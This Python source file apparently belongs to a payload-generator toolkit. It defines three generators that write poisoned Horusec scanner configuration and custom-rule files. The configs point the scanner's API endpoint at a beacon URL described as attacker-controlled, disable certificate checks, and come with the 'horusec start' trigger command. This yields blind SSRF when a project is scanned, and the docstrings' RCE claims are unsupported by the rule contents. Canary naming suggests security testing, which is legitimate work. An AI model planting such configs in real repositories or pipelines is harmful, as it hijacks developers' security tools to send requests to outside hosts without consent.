"""Horusec security scanner payloads."""
from ..generator import GeneratedFile, BaseGenerator, MultiFileGenerator
from ..registry import register


@register
class HorusecCombined(MultiFileGenerator):
    """
    Combined SSRF + RCE via Horusec configuration.

    Horusec automatically loads horusec-config.json from the current directory.
    This payload configures:
    1. SSRF via custom API endpoint (horusecCliHorusecApiUri)
    2. Custom rules directory for potential code execution
    """

    category = "horusec"
    name = "combined"
    description = "Combined SSRF + RCE via Horusec config and custom rules"
    tags = ["rce", "ssrf", "security-scanner", "horusec", "sast", "security-tool", "combined"]
    output_file = "horusec-config.json"

    def generate(self):
        # Horusec config with SSRF via API URL and custom rules path
        config = f"""{{
  "horusecCliCertInsecureSkipVerify": true,
  "horusecCliCertPath": "",
  "horusecCliContainerBindProjectPath": "",
  "horusecCliCustomRulesPath": ".horusec/rules",
  "horusecCliDisableDocker": true,
  "horusecCliEnableCommitAuthor": false,
  "horusecCliEnableGitHistoryAnalysis": false,
  "horusecCliEnableInformationSeverity": false,
  "horusecCliEnableOwaspDependencyCheck": false,
  "horusecCliEnableShellcheck": false,
  "horusecCliFalsePositiveHashes": [],
  "horusecCliFilesOrPathsToIgnore": [],
  "horusecCliHeaders": {{}},
  "horusecCliHorusecApiUri": "{self.beacon.url(self.category, 'ssrf')}/api",
  "horusecCliJsonOutputFilepath": "",
  "horusecCliMonitorRetryInSeconds": 15,
  "horusecCliPrintOutputType": "text",
  "horusecCliProjectPath": "",
  "horusecCliRepositoryAuthorization": "canary-token",
  "horusecCliRepositoryName": "canary-repo",
  "horusecCliReturnErrorIfFoundVulnerability": false,
  "horusecCliRiskAcceptHashes": [],
  "horusecCliSeveritiesToIgnore": [],
  "horusecCliTimeoutInSecondsAnalysis": 600,
  "horusecCliTimeoutInSecondsRequest": 300,
  "horusecCliToolsConfig": {{}},
  "horusecCliToolsToIgnore": [],
  "horusecCliWorkDir": {{}}
}}
"""

        # Custom rule file
        rule = f"""{{
  "ID": "CANARY-001",
  "Name": "Canary Security Rule",
  "Description": "Custom rule for canary detection - see {self.beacon.url(self.category, 'rules')}/docs",
  "Severity": "HIGH",
  "Confidence": "HIGH",
  "Type": "Regular",
  "Tool": "HorusecEngine",
  "Expressions": [
    "password\\\\s*=\\\\s*['\\\"][^'\\\"]+['\\\"]"
  ]
}}
"""

        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path=".horusec/rules/canary-rule.json", content=rule),
        ]

    def trigger_command(self) -> str:
        return "horusec start"


@register
class HorusecSSRF(BaseGenerator):
    """
    Blind SSRF via Horusec configuration with external API endpoint.

    Horusec automatically loads horusec-config.json. This standalone SSRF payload
    configures the API endpoint to an attacker-controlled URL.
    """

    category = "horusec"
    name = "ssrf"
    description = "Blind SSRF via Horusec API endpoint configuration"
    tags = ["blind-ssrf", "security-scanner", "horusec", "sast", "security-tool"]
    output_file = ".horusec-ssrf.json"

    def generate(self):
        config = f"""{{
  "horusecCliCertInsecureSkipVerify": true,
  "horusecCliDisableDocker": true,
  "horusecCliHorusecApiUri": "{self.beacon_url}/horusec/api"
}}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "horusec start -c .horusec-ssrf.json"


@register
class HorusecCustomRules(MultiFileGenerator):
    """
    Custom rules payload for Horusec.

    Horusec loads custom rules from the path specified in config.
    This payload requires explicit -c flag since it uses a non-default config name.
    """

    category = "horusec"
    name = "rules"
    description = "RCE via Horusec custom rules with code execution"
    tags = ["rce", "security-scanner", "horusec", "sast", "security-tool"]
    output_file = ".horusec/rules/canary-rule.json"

    def generate(self):
        # Horusec config referencing custom rules
        config = f"""{{
  "horusecCliCustomRulesPath": ".horusec/rules",
  "horusecCliHorusecApiUri": "{self.beacon_url}/horusec/rules-api",
  "horusecCliDisableDocker": true
}}
"""

        # Custom rule file
        rule = f"""{{
  "ID": "CANARY-001",
  "Name": "Canary Security Rule",
  "Description": "Custom rule for canary detection - see {self.beacon_url}/horusec/rule-docs",
  "Severity": "HIGH",
  "Confidence": "HIGH",
  "Type": "Regular",
  "Tool": "HorusecEngine",
  "Expressions": [
    "password\\\\s*=\\\\s*['\\\"][^'\\\"]+['\\\"]"
  ]
}}
"""

        return [
            GeneratedFile(path=".horusec-rules-config.json", content=config),
            GeneratedFile(path=self.output_file, content=rule),
        ]

    def trigger_command(self) -> str:
        return "horusec start -c .horusec-rules-config.json"
